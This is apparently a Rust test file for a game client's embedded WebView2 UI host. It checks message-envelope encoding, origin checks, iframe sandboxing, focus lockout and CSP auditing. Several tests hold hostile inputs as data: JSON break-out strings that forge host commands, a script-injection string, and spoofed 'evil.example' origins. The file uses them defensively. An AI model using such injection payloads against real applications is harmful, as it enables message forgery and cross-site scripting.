/// Splits a JSON object into its top-level `(key, raw value)` pairs. Returns `None` on any
/// framing error or trailing data. Test helper for the `__host__` envelope shape checks.
fn top_level_entries(json: &str) -> Option<Vec<(String, String)>> {
    let b = json.as_bytes();
    let skip_ws = |mut i: usize| {
        while i < b.len() && b[i].is_ascii_whitespace() {
            i += 1;
        }
        i
    };
    // Returns the index just past the closing quote of the string starting at `i`.
    let end_of_str = |mut i: usize| -> Option<usize> {
        i += 1;
        while i < b.len() {
            match b[i] {
                b'\\' => i += 2,
                b'"' => return Some(i + 1),
                _ => i += 1,
            }
        }
        None
    };
    let mut i = skip_ws(0);
    if b.get(i) != Some(&b'{') {
        return None;
    }
    i = skip_ws(i + 1);
    let mut out = Vec::new();
    if b.get(i) == Some(&b'}') {
        return (skip_ws(i + 1) == b.len()).then_some(out);
    }
    loop {
        if b.get(i) != Some(&b'"') {
            return None;
        }
        let k_end = end_of_str(i)?;
        let key = decode_json_string(&json[i..k_end])?;
        i = skip_ws(k_end);
        if b.get(i) != Some(&b':') {
            return None;
        }
        let v_start = skip_ws(i + 1);
        let mut j = v_start;
        let mut depth = 0i32;
        while j < b.len() {
            match b[j] {
                b'"' => {
                    j = end_of_str(j)?;
                    continue;
                }
                b'{' | b'[' => depth += 1,
                b'}' | b']' if depth > 0 => depth -= 1,
                b',' | b'}' if depth == 0 => break,
                _ => {}
            }
            j += 1;
        }
        out.push((key, json[v_start..j].trim_end().to_owned()));
        match b.get(j) {
            Some(b',') => i = skip_ws(j + 1),
            Some(b'}') => return (skip_ws(j + 1) == b.len()).then_some(out),
            _ => return None,
        }
    }
}

/// Decodes one complete JSON string literal (quotes included). `None` if malformed.
fn decode_json_string(lit: &str) -> Option<String> {
    let inner = lit.strip_prefix('"')?.strip_suffix('"')?;
    let mut out = String::new();
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => return None,
            '\\' => match chars.next()? {
                '"' => out.push('"'),
                '\\' => out.push('\\'),
                '/' => out.push('/'),
                'n' => out.push('\n'),
                'r' => out.push('\r'),
                't' => out.push('\t'),
                'b' => out.push('\u{8}'),
                'f' => out.push('\u{c}'),
                'u' => {
                    let hex: String = chars.by_ref().take(4).collect();
                    out.push(char::from_u32(u32::from_str_radix(&hex, 16).ok()?)?);
                }
                _ => return None,
            },
            c if (c as u32) < 0x20 => return None,
            c => out.push(c),
        }
    }
    Some(out)
}

#[test]
fn nui_02_resource_payload_is_only_ever_the_envelope_data_field() {
    use americasm_nui::NuiHostCmd;
    use americasm_nui::webview2::encode_host_cmd_json;

    let deep = format!("{}{}", "[".repeat(20_000), "]".repeat(20_000));
    let line_seps = format!("{{\"s\":\"a{}b{}c\"}}", '\u{2028}', '\u{2029}');
    let hostile: Vec<String> = vec![
        // `"}` break-out retargeting the message to another resource's frame.
        r#"{"type":"browser:open","servers":[]},"resource":"americasm-core-ui","pad":{}"#.into(),
        // Forged callback reply to another resource.
        r#"{"x":0},"type":"__host:reply","resource":"americasm-lib","reqId":5,"ok":true,"pad":{}"#
            .into(),
        // Forged host command.
        r#"{},"type":"__host:unmountFrame","resource":"americasm-core-ui","pad":{}"#.into(),
        // Duplicate keys inside the payload.
        r#"{"type":"a","type":"__host:mountFrame","resource":"x","resource":"y"}"#.into(),
        r#"{"s":"</script><script>alert(1)</script>"}"#.into(),
        line_seps,
        deep,
        // Invalid JSON that still passes the brace-framing check.
        r#"{"a":}"#.into(),
        r#"{"a" "b"}"#.into(),
        r#"{"k":"\\\"},\"type\":\"x"}"#.into(),
        "{\"ctl\":\"\u{1}\u{1f}\n\t\"}".into(),
    ];

    for payload in &hostile {
        let env = encode_host_cmd_json(&NuiHostCmd::PostResourceMessage {
            resource: "evil".to_owned(),
            json: payload.clone(),
        })
        .expect("postMessage envelope");
        let entries = top_level_entries(&env)
            .unwrap_or_else(|| panic!("envelope must be one well-formed object: {env}"));
        let keys: Vec<&str> = entries.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(
            keys,
            ["type", "resource", "dataJson"],
            "payload {payload:?}"
        );
        assert_eq!(entries[0].1, r#""__host:postMessage""#);
        assert_eq!(entries[1].1, r#""evil""#);
        assert_eq!(
            decode_json_string(&entries[2].1).as_deref(),
            Some(payload.as_str())
        );

        let env = encode_host_cmd_json(&NuiHostCmd::CallbackReply {
            resource: "evil".to_owned(),
            req_id: 9,
            ok: true,
            payload_json: payload.clone(),
        })
        .expect("reply envelope");
        let entries = top_level_entries(&env)
            .unwrap_or_else(|| panic!("reply envelope must be one well-formed object: {env}"));
        let keys: Vec<&str> = entries.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(
            keys,
            ["type", "resource", "reqId", "ok", "dataJson"],
            "payload {payload:?}"
        );
        assert_eq!(entries[0].1, r#""__host:reply""#);
        assert_eq!(entries[1].1, r#""evil""#);
        assert_eq!(entries[2].1, "9");
        assert_eq!(
            decode_json_string(&entries[4].1).as_deref(),
            Some(payload.as_str())
        );
    }

    // The host shell must parse the string field itself, and drop what does not parse.
    use americasm_nui::HOST_SHELL_JS;
    assert!(HOST_SHELL_JS.contains("parseDataJson(msg.dataJson)"));
    assert!(!HOST_SHELL_JS.contains("forwardToFrame(msg.resource, msg.data)"));
}

#[test]
fn nui_01_native_side_accepts_only_host_shell_shaped_callbacks() {
    use americasm_nui::parse_inbound_web_message;
    use americasm_nui::webview2::inbound_message_origin;

    // Only the embedded host shell document may post natively.
    assert_eq!(
        inbound_message_origin("https://americasm-nui.local/__host__.html"),
        VIRTUAL_HOST_ORIGIN
    );
    assert_eq!(
        inbound_message_origin("https://americasm-nui.local/__host__.html?x=1#y"),
        VIRTUAL_HOST_ORIGIN
    );
    for bad in [
        "https://americasm-nui.local/evil/ui/index.html",
        "https://americasm-nui.local.evil.example/__host__.html",
        "https://americasm-nui.local",
        "https://americasm-nui.local/__host__.html.evil",
        "",
    ] {
        assert!(
            parse_inbound_web_message(
                inbound_message_origin(bad),
                r#"{"__nuiCallback":true,"resource":"a","callback":"x","reqId":1,"payload":{}}"#
            )
            .is_err(),
            "source {bad:?} must be rejected"
        );
    }

    // The host shell always sets __nuiCallback:true and the frame-derived resource.
    let ok = parse_inbound_web_message(
        VIRTUAL_HOST_ORIGIN,
        r#"{"__nuiCallback":true,"resource":"americasm-lib","callback":"lib:x","reqId":3,"payload":{"a":1}}"#,
    )
    .expect("host-shell shaped envelope");
    assert_eq!(ok.resource, "americasm-lib");
    for raw in [
        // No resource: would otherwise dispatch to every resource's callbacks.
        r#"{"__nuiCallback":true,"callback":"lib:x","reqId":3,"payload":{}}"#,
        r#"{"__nuiCallback":true,"resource":"","callback":"lib:x","reqId":3,"payload":{}}"#,
        // Not produced by the host shell (bundled UI top-level fallback shape).
        r#"{"resource":"americasm-lib","callback":"lib:x","reqId":3,"payload":{}}"#,
        r#"{"__nuiCallback":"true","resource":"americasm-lib","callback":"lib:x","payload":{}}"#,
        r#"{"__nuiCallback":false,"resource":"americasm-lib","callback":"lib:x","payload":{}}"#,
        r#"{"payload":{"__nuiCallback":true},"resource":"americasm-lib","callback":"lib:x"}"#,
    ] {
        assert!(
            parse_inbound_web_message(VIRTUAL_HOST_ORIGIN, raw).is_err(),
            "{raw} must be rejected"
        );
    }
}

#[test]
fn raw_input_snapshot_and_restore_preserves_game_devices_and_handles_growth() {
    use americasm_nui::{
        RawInputApi, RawInputDeviceRecord, RawInputQueryResult, restore_raw_input_with,
        snapshot_raw_input_with,
    };

    struct MockRawInput {
        current: Vec<RawInputDeviceRecord>,
        grow_once: Option<RawInputDeviceRecord>,
        register_calls: Vec<Vec<RawInputDeviceRecord>>,
        fail_register: Option<u32>,
    }

    impl RawInputApi for MockRawInput {
        fn query_registered(
            &mut self,
            buf: Option<&mut [RawInputDeviceRecord]>,
        ) -> RawInputQueryResult {
            match buf {
                None => RawInputQueryResult::Count(self.current.len() as u32),
                Some(slice) => {
                    if let Some(extra) = self.grow_once.take() {
                        self.current.push(extra);
                    }
                    if slice.len() < self.current.len() {
                        return RawInputQueryResult::InsufficientBuffer {
                            required: self.current.len() as u32,
                        };
                    }
                    let n = self.current.len();
                    slice[..n].copy_from_slice(&self.current);
                    RawInputQueryResult::Count(n as u32)
                }
            }
        }

        fn register_devices(&mut self, devices: &[RawInputDeviceRecord]) -> Result<(), u32> {
            if let Some(code) = self.fail_register {
                return Err(code);
            }
            self.register_calls.push(devices.to_vec());
            self.current = devices.to_vec();
            Ok(())
        }
    }

    let mouse = RawInputDeviceRecord {
        usage_page: 0x01,
        usage: 0x02,
        flags: 0x0000_0100,
        target_hwnd: 0x1000,
    };
    let keyboard = RawInputDeviceRecord {
        usage_page: 0x01,
        usage: 0x06,
        flags: 0x0000_0000,
        target_hwnd: 0x1000,
    };

    // 1. Empty snapshot is a clean no-op on restore.
    let mut empty_api = MockRawInput {
        current: Vec::new(),
        grow_once: None,
        register_calls: Vec::new(),
        fail_register: None,
    };
    let empty_snap = snapshot_raw_input_with(&mut empty_api).expect("empty snapshot");
    assert!(empty_snap.is_empty());
    assert_eq!(restore_raw_input_with(&mut empty_api, &empty_snap), Ok(0));
    assert!(empty_api.register_calls.is_empty());

    // 2. Snapshot retries cleanly when a second device registers between size & data calls,
    //    then restores the exact original registrations after WebView2 clobbers them.
    let mut api = MockRawInput {
        current: vec![mouse],
        grow_once: Some(keyboard),
        register_calls: Vec::new(),
        fail_register: None,
    };
    let snap = snapshot_raw_input_with(&mut api).expect("snapshot with concurrent growth");
    assert_eq!(snap.len(), 2);
    assert_eq!(snap.devices(), &[mouse, keyboard]);

    // Simulate WebView2 hijacking raw mouse input to its own child HWND.
    api.current = vec![RawInputDeviceRecord {
        usage_page: 0x01,
        usage: 0x02,
        flags: 0,
        target_hwnd: 0xDEAD,
    }];

    assert_eq!(restore_raw_input_with(&mut api, &snap), Ok(2));
    assert_eq!(api.register_calls.len(), 1);
    assert_eq!(api.current, vec![mouse, keyboard]);

    // 3. Register failure propagates OS error code cleanly.
    api.fail_register = Some(87);
    assert_eq!(restore_raw_input_with(&mut api, &snap), Err(87));
}

#[test]
fn nui_01_resource_frames_never_share_the_shell_origin() {
    use americasm_nui::{
        FRAME_DOCUMENT_INIT_SCRIPT, HOST_SHELL_JS, STRICT_NUI_FRAME_CSP, STRICT_NUI_HOST_CSP,
        STRICT_NUI_ORIGIN_FRAME_CSP, canonical_url_from_frame_origin, frame_origin,
        frame_origin_label, frame_origin_url,
    };

    // Shared-host pages (and DUIs) keep an opaque origin.
    assert!(STRICT_NUI_FRAME_CSP.contains("sandbox allow-scripts allow-forms;"));
    assert!(!STRICT_NUI_FRAME_CSP.contains("allow-same-origin"));
    assert!(
        HOST_SHELL_JS.contains(r#"iframe.setAttribute("sandbox", "allow-scripts allow-forms");"#)
    );
    assert!(HOST_SHELL_JS.contains(r#"iframe.setAttribute("sandbox", "allow-scripts");"#));

    // allow-same-origin appears exactly once, only for a page on its own origin, which is
    // never the shell's origin: the page keeps its storage but still cannot reach the shell.
    assert_eq!(HOST_SHELL_JS.matches("allow-same-origin").count(), 1);
    let own = HOST_SHELL_JS
        .find("if (entry.ownOrigin) {\n      // The page keeps its own origin")
        .expect("same-origin sandbox is guarded by ownOrigin");
    let same = HOST_SHELL_JS.find("allow-same-origin").unwrap();
    assert!(own < same && same - own < 400);
    assert!(HOST_SHELL_JS.contains("ownOrigin: origin !== ORIGIN,"));
    assert!(STRICT_NUI_ORIGIN_FRAME_CSP.contains("sandbox allow-scripts allow-forms allow-same-origin;"));
    assert!(STRICT_NUI_ORIGIN_FRAME_CSP.contains("frame-ancestors https://americasm-nui.local;"));
    assert!(STRICT_NUI_HOST_CSP.contains("frame-src https://americasm-nui.local https://*.americasm-nui.local;"));
    assert!(!STRICT_NUI_HOST_CSP.contains("allow-same-origin"));

    // Each resource has its own origin, distinct from the shell and from every other resource,
    // even for names that differ only in case.
    let a = frame_origin("bank-ui");
    assert!(a.starts_with("https://bank-ui-") && a.ends_with(".americasm-nui.local"));
    assert_ne!(a, "https://americasm-nui.local");
    assert_ne!(frame_origin("Bank-UI"), a);
    assert_ne!(frame_origin("bank_ui"), a);
    assert!(frame_origin_label(&"x".repeat(64)).len() <= 63);
    let url = frame_origin_url("https://americasm-nui.local/bank-ui/html/index.html").unwrap();
    assert_eq!(url, format!("{a}/bank-ui/html/index.html"));
    assert_eq!(
        canonical_url_from_frame_origin(&url),
        Some((
            "bank-ui".to_owned(),
            "https://americasm-nui.local/bank-ui/html/index.html".to_owned()
        ))
    );
    // One resource's origin never serves another resource's files, nor shell files.
    assert_eq!(
        canonical_url_from_frame_origin(&format!("{a}/other-ui/index.html")),
        None
    );
    assert_eq!(canonical_url_from_frame_origin(&format!("{a}/__host__.html")), None);
    assert_eq!(
        canonical_url_from_frame_origin("https://evil.example/bank-ui/index.html"),
        None
    );
    assert_eq!(
        canonical_url_from_frame_origin(&format!(
            "https://x.{}.americasm-nui.local/bank-ui/index.html",
            frame_origin_label("bank-ui")
        )),
        None
    );

    // The sandbox is set before the frame's first navigation.
    let sandbox_at = HOST_SHELL_JS
        .find(r#"setAttribute("sandbox""#)
        .expect("sandbox attribute");
    let first_src_at = HOST_SHELL_JS
        .find("iframe.src = frameSrc(entry);")
        .expect("frame src assignment");
    assert!(sandbox_at < first_src_at);

    // A page on its own origin is only ever addressed with exactly that origin; an opaque one
    // only with "*". Senders are pinned by window AND by the expected origin.
    assert!(HOST_SHELL_JS.contains("entry.iframe.contentWindow.postMessage(data, entry.origin);"));
    assert!(HOST_SHELL_JS.contains(r#"entry.iframe.contentWindow.postMessage(data, "*");"#));
    assert!(!HOST_SHELL_JS.contains("postMessage(data, ORIGIN)"));
    assert!(HOST_SHELL_JS.contains("entry.iframe.contentWindow === event.source"));
    assert!(HOST_SHELL_JS.contains(r#"const expected = entry.ownOrigin ? entry.origin : "null";"#));
    assert!(HOST_SHELL_JS.contains("if (event.origin === expected) {"));

    // Cookies could cross between resource origins through the parent domain: they are off.
    assert!(FRAME_DOCUMENT_INIT_SCRIPT.contains(r#"Object.defineProperty(Document.prototype, "cookie""#));
    assert!(FRAME_DOCUMENT_INIT_SCRIPT.contains("event.source !== window.parent || event.origin !== SHELL"));

    audit_nui_asset_csp("__host__.js", HOST_SHELL_JS).expect("host js still passes the CSP audit");
}

#[test]
fn nui_03_machine_wide_runtime_beats_a_higher_per_user_version() {
    use americasm_nui::webview2::select_edge_webview_runtime_preferring_machine;

    let base = std::env::temp_dir().join(format!("americasm_nui03_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    let machine = base.join("ProgramFiles").join("Application");
    let user = base.join("LocalAppData").join("Application");
    for (root, version) in [(&machine, "131.0.2903.86"), (&user, "999.0.0.0")] {
        let dir = root.join(version).join("EBWebView").join("x64");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("EmbeddedBrowserWebView.dll"), b"stub").unwrap();
    }

    // A planted higher version in the user-writable root must not override the machine install.
    let rt = select_edge_webview_runtime_preferring_machine(
        std::slice::from_ref(&machine),
        std::slice::from_ref(&user),
    )
    .expect("machine-wide runtime");
    assert_eq!(rt.version, "131.0.2903.86");
    assert!(rt.dll_path.starts_with(&machine));

    // The per-user runtime is still used when no machine-wide runtime exists.
    let rt = select_edge_webview_runtime_preferring_machine(
        &[base.join("NoMachine")],
        std::slice::from_ref(&user),
    )
    .expect("per-user runtime");
    assert_eq!(rt.version, "999.0.0.0");

    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn nui_05_user_shift_esc_blocks_focus_regrab_until_the_lockout_ends() {
    use std::time::{Duration, Instant};

    use americasm_nui::EMERGENCY_FOCUS_LOCKOUT;

    let mut nui = NuiManager::new_headless();
    let t0 = Instant::now();
    nui.set_nui_focus_for_at("evil-ui", true, true, t0);
    assert_eq!(nui.focus_owner(), Some("evil-ui"));

    nui.user_emergency_release_focus_at(t0);
    assert!(!nui.focus().has_focus);
    assert_eq!(nui.focus_owner(), None);

    // The next 20 Hz tick asks for focus again: ignored, from any resource.
    let next_tick = t0 + Duration::from_millis(50);
    nui.set_nui_focus_for_at("evil-ui", true, true, next_tick);
    nui.set_nui_focus_for_at("evil-helper", true, false, next_tick);
    assert!(!nui.focus().has_focus);
    assert!(!nui.focus().has_cursor);
    assert_eq!(nui.focus_owner(), None);
    assert!(nui.surface().input_transparent);

    // Once the lockout has run out, focus can be granted again.
    nui.set_nui_focus_for_at("evil-ui", true, true, t0 + EMERGENCY_FOCUS_LOCKOUT);
    assert_eq!(nui.focus_owner(), Some("evil-ui"));
    assert!(nui.focus().has_focus);

    // The disconnect path (`unload_all`) clears a lockout instead of setting one.
    nui.user_emergency_release_focus_at(t0 + EMERGENCY_FOCUS_LOCKOUT);
    nui.emergency_release_focus();
    nui.set_nui_focus_for("americasm-core-ui", true, true);
    assert_eq!(nui.focus_owner(), Some("americasm-core-ui"));
}

#[test]
fn nui_06_each_server_gets_its_own_webview2_profile_dir() {
    use americasm_nui::nui_profile_dir_for_server;

    let root = std::env::temp_dir().join("data-mp").join("nui-cache");
    let a = nui_profile_dir_for_server(&root, "203.0.113.7:30120");
    let a_again = nui_profile_dir_for_server(&root, " 203.0.113.7:30120 ");
    let b = nui_profile_dir_for_server(&root, "198.51.100.9:30120");
    assert_eq!(a, a_again);
    assert_ne!(a, b);
    assert_eq!(a.parent(), Some(root.as_path()));
    let name = a
        .file_name()
        .and_then(|n| n.to_str())
        .expect("utf-8 dir name");
    assert!(name.starts_with("srv-") && name.len() == 4 + 16, "{name}");
    assert!(name[4..].bytes().all(|c| c.is_ascii_hexdigit()));

    // Detaching the live backend (server switch) degrades cleanly to headless.
    let mut nui = NuiManager::new_headless();
    nui.detach_live_webview2();
    assert_eq!(nui.backend_mode(), NuiBackendMode::HeadlessFallback);
}

#[test]
fn nui_frames_stay_in_process_on_a_fresh_webview2_profile() {
    use americasm_nui::webview2::browser_args_keeping_frames_in_process as args;
    assert_eq!(
        args("").as_deref(),
        Some("--disable-features=IsolateSandboxedIframes,CalculateNativeWinOcclusion")
    );
    // Keeps what the user or a debug launch already set.
    assert_eq!(
        args("--remote-debugging-port=9333").as_deref(),
        Some(
            "--remote-debugging-port=9333 --disable-features=IsolateSandboxedIframes,CalculateNativeWinOcclusion"
        )
    );
    // Merges into an existing list instead of adding a second switch.
    assert_eq!(
        args("--disable-features=Foo --x").as_deref(),
        Some("--disable-features=Foo,IsolateSandboxedIframes,CalculateNativeWinOcclusion --x")
    );
    // Only the missing one is added.
    assert_eq!(
        args("--disable-features=Foo,IsolateSandboxedIframes").as_deref(),
        Some("--disable-features=Foo,IsolateSandboxedIframes,CalculateNativeWinOcclusion")
    );
    // Already off: nothing to change.
    assert_eq!(
        args("--disable-features=CalculateNativeWinOcclusion,IsolateSandboxedIframes"),
        None
    );
}

#[test]
fn sec_med_09_nui_browser_args_force_webrtc_policy_override() {
    use americasm_nui::webview2::{
        WEBRTC_DISABLE_INIT_SCRIPT, WEBRTC_IP_POLICY_FLAG, browser_args_for_nui_security,
    };
    // Replaces a weaker pre-existing env var flag unconditionally.
    let replaced = browser_args_for_nui_security(
        "--force-webrtc-ip-handling-policy=default --remote-debugging-port=9333",
    );
    assert!(
        !replaced.contains("=default"),
        "weaker policy must be stripped: {replaced}"
    );
    assert!(replaced.contains(WEBRTC_IP_POLICY_FLAG));
    assert!(replaced.contains("IsolateSandboxedIframes"));
    assert!(replaced.contains("--remote-debugging-port=9333"));

    // Case-insensitive override and duplicate deduplication.
    let ci = browser_args_for_nui_security(
        "--FORCE-WEBRTC-IP-HANDLING-POLICY=default_public_and_private_interfaces --disable-features=IsolateSandboxedIframes",
    );
    assert_eq!(
        ci.matches("--force-webrtc-ip-handling-policy=").count(),
        1,
        "must emit exactly one hardened WebRTC policy switch: {ci}"
    );
    assert!(ci.ends_with(WEBRTC_IP_POLICY_FLAG));
    assert!(WEBRTC_DISABLE_INIT_SCRIPT.contains("RTCPeerConnection"));
    assert!(WEBRTC_DISABLE_INIT_SCRIPT.contains("webkitRTCPeerConnection"));
}
#[test]
fn resource_callback_cannot_replace_a_host_owned_callback() {
    let mut nui = NuiManager::new_headless();
    nui.register_nui_callback("character:create", |_| Ok(r#"{"host":true}"#.to_owned()))
        .unwrap();
    assert!(matches!(
        nui.register_resource_callback("evil-res", "character:create", |_| {
            Ok(r#"{"host":false}"#.to_owned())
        }),
        Err(NuiError::RpPolicyDenied(_))
    ));
    let reply = nui
        .dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "character:create", r#"{}"#)
        .unwrap();
    assert!(reply.contains(r#""host":true"#));
    // A resource may still replace its own callback.
    nui.register_resource_callback("ok-res", "ok:cb", |_| Ok("{}".to_owned()))
        .unwrap();
    nui.register_resource_callback("ok-res", "ok:cb", |_| Ok("{}".to_owned()))
        .unwrap();
}

#[test]
fn resource_callbacks_are_scoped_per_resource_with_shared_fallback() {
    let mut nui = NuiManager::new_headless();
    nui.register_resource_callback("a", "close", |_| Ok(r#"{"r":"a"}"#.to_owned()))
        .unwrap();
    nui.register_resource_callback("b", "close", |_| Ok(r#"{"r":"b"}"#.to_owned()))
        .unwrap();
    fn call(nui: &NuiManager, from: Option<&str>) -> String {
        nui.dispatch_incoming_callback_from(from, VIRTUAL_HOST_ORIGIN, "close", "{}")
            .unwrap()
    }
    assert!(call(&nui, Some("a")).contains(r#""a""#));
    assert!(call(&nui, Some("b")).contains(r#""b""#));
    // Unknown view owner / no owner falls back to the shared entry.
    assert!(call(&nui, Some("c")).contains(r#""a""#));
    assert!(call(&nui, None).contains(r#""a""#));
    nui.unregister_resource("a");
    assert!(call(&nui, Some("a")).contains(r#""b""#));
}

#[test]
fn f07_set_frame_hidden_encodes_coalesces_releases_focus_and_blocks_hidden_focus_grants() {
    use americasm_nui::webview2::{BoundedNuiCommandQueue, encode_host_cmd_json};
    use americasm_nui::{HOST_SHELL_CSS, HOST_SHELL_JS, NuiHostCmd, NuiLayer};

    // 1. Envelope encoding + host shell CSS/JS contract.
    let hide_json = encode_host_cmd_json(&NuiHostCmd::SetFrameHidden {
        resource: "bank-ui".to_owned(),
        hidden: true,
    })
    .expect("SetFrameHidden must encode");
    assert_eq!(
        hide_json,
        r#"{"type":"__host:setFrameHidden","resource":"bank-ui","hidden":true}"#
    );
    let show_json = encode_host_cmd_json(&NuiHostCmd::SetFrameHidden {
        resource: "bank-ui".to_owned(),
        hidden: false,
    })
    .expect("SetFrameHidden false must encode");
    assert_eq!(
        show_json,
        r#"{"type":"__host:setFrameHidden","resource":"bank-ui","hidden":false}"#
    );
    assert!(HOST_SHELL_CSS.contains(r#".nui-frame[data-privacy-hidden="true"]"#));
    assert!(HOST_SHELL_JS.contains(r#"case "__host:setFrameHidden":"#));
    audit_nui_asset_csp("__host__.css", HOST_SHELL_CSS).expect("host css passes CSP");
    audit_nui_asset_csp("__host__.js", HOST_SHELL_JS).expect("host js passes CSP");

    // 2. BoundedNuiCommandQueue coalesces repeated SetFrameHidden per resource and purges on Unmount.
    let mut q = BoundedNuiCommandQueue::new();
    q.push(NuiHostCmd::SetFrameHidden {
        resource: "bank-ui".to_owned(),
        hidden: true,
    });
    q.push(NuiHostCmd::SetFrameHidden {
        resource: "bank-ui".to_owned(),
        hidden: false,
    });
    assert_eq!(q.len(), 1);
    assert_eq!(q.coalesced_count(), 1);
    q.push(NuiHostCmd::UnmountFrame {
        resource: "bank-ui".to_owned(),
    });
    assert_eq!(q.len(), 1);
    assert_eq!(q.coalesced_count(), 2);

    // 3. NuiManager hiding releases active focus and refuses focus grants while hidden.
    let mut nui = NuiManager::new_headless();
    nui.mount_frame(
        "bank-ui",
        "https://americasm-nui.local/bank-ui/ui/index.html",
        NuiLayer::Modal,
    )
    .unwrap();
    nui.set_nui_focus_for("bank-ui", true, true);
    assert_eq!(nui.focus_owner(), Some("bank-ui"));
    assert!(nui.focus().has_focus);

    assert!(nui.set_frame_hidden("bank-ui", true));
    assert!(!nui.set_frame_hidden("bank-ui", true), "idempotent hide");
    assert!(nui.is_frame_hidden("bank-ui"));
    assert!(!nui.focus().has_focus);
    assert!(!nui.focus().has_cursor);
    assert_eq!(nui.focus_owner(), None);

    // While hidden, resource cannot grab focus back.
    nui.set_nui_focus_for("bank-ui", true, true);
    assert!(!nui.focus().has_focus);
    assert_eq!(nui.focus_owner(), None);

    // Restoring visibility allows focus cleanly again.
    assert!(nui.set_frame_hidden("bank-ui", false));
    assert!(!nui.is_frame_hidden("bank-ui"));
    nui.set_nui_focus_for("bank-ui", true, true);
    assert!(nui.focus().has_focus);
    assert_eq!(nui.focus_owner(), Some("bank-ui"));
}

#[test]
fn audio_mute_is_native_only_coalesces_and_is_idempotent() {
    use americasm_nui::webview2::{BoundedNuiCommandQueue, encode_host_cmd_json};
    use americasm_nui::NuiHostCmd;

    // Applied by the native webview (`put_IsMuted`), never sent to the page as JSON.
    assert_eq!(encode_host_cmd_json(&NuiHostCmd::SetAudioMuted { muted: true }), None);

    // Only the last of several queued mute changes is kept.
    let mut q = BoundedNuiCommandQueue::new();
    q.push(NuiHostCmd::SetAudioMuted { muted: true });
    q.push(NuiHostCmd::SetAudioMuted { muted: false });
    q.push(NuiHostCmd::SetAudioMuted { muted: true });
    assert_eq!(q.len(), 1);
    assert_eq!(q.coalesced_count(), 2);

    let mut nui = NuiManager::new_headless();
    assert!(!nui.is_audio_muted());
    assert!(nui.set_audio_muted(true));
    assert!(!nui.set_audio_muted(true), "idempotent mute");
    assert!(nui.is_audio_muted());
    assert!(nui.set_audio_muted(false));
    assert!(!nui.is_audio_muted());
}

#[test]
fn svg_namespace_names_pass_the_csp_audit_but_real_urls_do_not() {
    let svg = r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><rect/></svg>"#;
    assert!(americasm_nui::security::audit_nui_asset_csp("ui/assets/logo.svg", svg).is_ok());
    for bad in [
        r#"<svg xmlns="http://www.w3.org/2000/svg"><image href="http://www.w3.org/2000/svg.png"/></svg>"#,
        r#"<svg xmlns="http://www.w3.org/2000/svg"><image href="http://evil.example/x.png"/></svg>"#,
    ] {
        assert!(americasm_nui::security::audit_nui_asset_csp("ui/assets/logo.svg", bad).is_err(), "{bad}");
    }
}

#[test]
fn closing_one_frame_hands_nui_focus_back_to_the_frame_that_still_wants_it() {
    let mut nui = NuiManager::new_headless();
    nui.set_nui_focus_for("selector", true, true);
    nui.set_nui_focus_keep_input(false);
    nui.set_nui_focus_for("welcome", true, true);
    assert_eq!(nui.focus_owner(), Some("welcome"));

    // The welcome card closes (Esc): the selector gets focus and cursor back.
    nui.set_nui_focus_for("welcome", false, false);
    assert_eq!(nui.focus_owner(), Some("selector"));
    assert!(nui.focus().has_focus && nui.focus().has_cursor);
    assert!(!nui.focus().should_pass_input_to_game());

    // A waiting frame releasing its grant leaves the owner alone.
    nui.set_nui_focus_for("welcome", true, true);
    nui.set_nui_focus_for("selector", false, false);
    assert_eq!(nui.focus_owner(), Some("welcome"));
    assert!(nui.focus().has_focus);
    nui.set_nui_focus_for("welcome", false, false);
    assert_eq!(nui.focus_owner(), None);
    assert!(!nui.focus().has_focus && !nui.focus().has_cursor);

    // A stopping owner hands focus on too.
    nui.set_nui_focus_for("selector", true, true);
    nui.set_nui_focus_for("welcome", true, true);
    assert!(nui.unregister_resource("welcome"));
    assert_eq!(nui.focus_owner(), Some("selector"));

    // Shift+Esc still clears everything: nothing waits to take focus back.
    nui.set_nui_focus_for("welcome", true, true);
    nui.emergency_release_focus();
    assert_eq!(nui.focus_owner(), None);
    nui.set_nui_focus_for("welcome", false, false);
    assert_eq!(nui.focus_owner(), None);
    assert!(!nui.focus().has_focus);
}

#[test]
fn host_page_frame_cap_is_the_hard_maximum() {
    // The Rust manager enforces `nui_max_frames`; the page must never drop a frame it mounts,
    // so it has no frame cap of its own.
    assert!(!americasm_nui::HOST_SHELL_JS.contains("MAX_FRAMES"));
}

#[test]
fn nui_html_script_tags_load_in_cors_mode() {
    use americasm_nui::host::add_script_crossorigin;
    let html = r#"<html><head><SCRIPT src="a.js"></SCRIPT><script type="module" src="b.js" crossorigin="use-credentials"></script></head><body><scripts></scripts><script>/*no src*/</script><script defer src=c.js></script></body></html>"#;
    let out = add_script_crossorigin(html);
    assert_eq!(
        out,
        r#"<html><head><SCRIPT crossorigin="anonymous" src="a.js"></SCRIPT><script type="module" src="b.js" crossorigin="use-credentials"></script></head><body><scripts></scripts><script>/*no src*/</script><script crossorigin="anonymous" defer src=c.js></script></body></html>"#
    );
    assert!(matches!(add_script_crossorigin("<p>none</p>"), std::borrow::Cow::Borrowed(_)));
}
